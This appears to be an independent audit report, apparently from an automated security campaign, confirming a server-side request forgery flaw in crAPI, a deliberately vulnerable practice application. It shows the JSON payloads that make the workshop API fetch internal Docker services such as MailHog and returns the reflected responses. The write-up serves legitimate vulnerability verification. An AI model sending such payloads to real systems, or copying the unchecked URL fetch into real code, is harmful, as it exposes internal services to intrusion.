# H14 audit — independent SSRF reproduction

**Hypothesis:** POST contact_mechanic (workshop) issues server-side HTTP GET to the client-supplied `mechanic_api` URL and returns the response body, enabling SSRF to internal or localhost targets.

**Class:** ssrf  
**Endpoint:** `POST /workshop/api/merchant/contact_mechanic` (`mechanic_api` parameter)  
**Auditor method:** independent-subagent (no verifier evidence consulted)  
**Campaign:** crapi-20260802-215628  
**Base URL:** http://localhost:8888  
**Verdict:** **audited-confirmed**

## Setup (independent)

1. Registered a fresh user (`audit-h14-<ts>@example.com`) via `POST /identity/api/auth/signup`.
2. Logged in via `POST /identity/api/auth/login` and obtained a Bearer JWT.
3. Did **not** read verifier evidence or pedagogical challenge solutions.
4. Success criterion chosen independently: if the workshop API returns a body under `response_from_mechanic_api` that matches content only available from a URL I chose (especially internal Docker services not intended as the public merchant target), server-side fetch + reflection is proven.

## Requests

All requests:

```http
POST /workshop/api/merchant/contact_mechanic HTTP/1.1
Host: localhost:8888
Authorization: Bearer <user JWT>
Content-Type: application/json
```

### Probe A — internal MailHog (primary proof)

Client-supplied URL: `http://mailhog:8025/` (Docker-internal mail catcher; not the legitimate mechanic report API).

```json
{
  "mechanic_api": "http://mailhog:8025/",
  "mechanic_code": "AUDIT_MARKER_H14_A7F3C91B",
  "problem_details": "independent auditor SSRF reproduction H14",
  "vin": "0AUDITH14VIN00001",
  "repeat_request_if_failed": false,
  "number_of_repeats": 1
}
```

**Observed:** HTTP 200 from gateway with:

```json
{
  "response_from_mechanic_api": "<!DOCTYPE html>\n<html ng-app=\"mailhogApp\">\n  <head>\n    <title>MailHog</title>...",
  "status": 200
}
```

- Reflected body length ≈ 18436 chars
- Contains distinctive markers: `<title>MailHog</title>`, `ng-app="mailhogApp"`
- This HTML is the internal MailHog UI served on the Docker network hostname `mailhog`, reached by the **workshop backend** after I only talked to `localhost:8888`

### Probe B — internal `crapi-web`

Client-supplied URL: `http://crapi-web/`

**Observed:** HTTP 200; `response_from_mechanic_api` begins with the crAPI SPA:

```html
<!doctype html><html lang="en">...
```

and includes OWASP-related meta/keywords from the front-end bundle HTML.

### Probe C — internal `crapi-identity:8080`

Client-supplied URL: `http://crapi-identity:8080/`

**Observed:** HTTP 400 with reflected upstream error text:

```json
{
  "response_from_mechanic_api": "Bad Request\r\nThis combination of host and port requires TLS.\r\n",
  "status": 400
}
```

Proves the server opened a connection to the identity service hostname and returned its response body/status.

### Negative / contrast cases

| `mechanic_api` | Result |
|---|---|
| `http://127.0.0.1:8888/` | `{"message":"Could not connect to mechanic api."}` — host port 8888 is not reachable **from inside** the workshop container (expected; SSRF runs server-side) |
| `http://no-such-host-h14-audit.invalid/` | same connect failure |
| `http://mailhog:8025/` | success + full internal HTML (above) |

Host-loopback via published ports fails from the server process, while Docker service DNS succeeds — consistent with classic container SSRF, not with mere client-side fetch.

## Why this confirms the finding

1. I fully control `mechanic_api`.
2. The workshop service performs an outbound HTTP GET to that URL (server-side).
3. The upstream response body and status are returned to me as `response_from_mechanic_api` / `status`.
4. Reachable targets include **internal** services (`mailhog`, `crapi-web`, `crapi-identity`) that a normal browser user is not meant to pivot into via this merchant API.

## Source corroboration (optional, post-live)

`targets/crapi/services/workshop/crapi/merchant/views.py` `ContactMechanicView.post` takes `request_data["mechanic_api"]` and calls `requests.get(request_url, ...)` with no allowlist, then returns the JSON/text body. Live behavior matches that design; the audit rests on the live probes above, not on source alone.

## Conclusion

**audited-confirmed.** Independent reproduction with own markers (`AUDIT_MARKER_H14_A7F3C91B`) and own success criterion (MailHog internal HTML reflection via `mechanic_api=http://mailhog:8025/`).
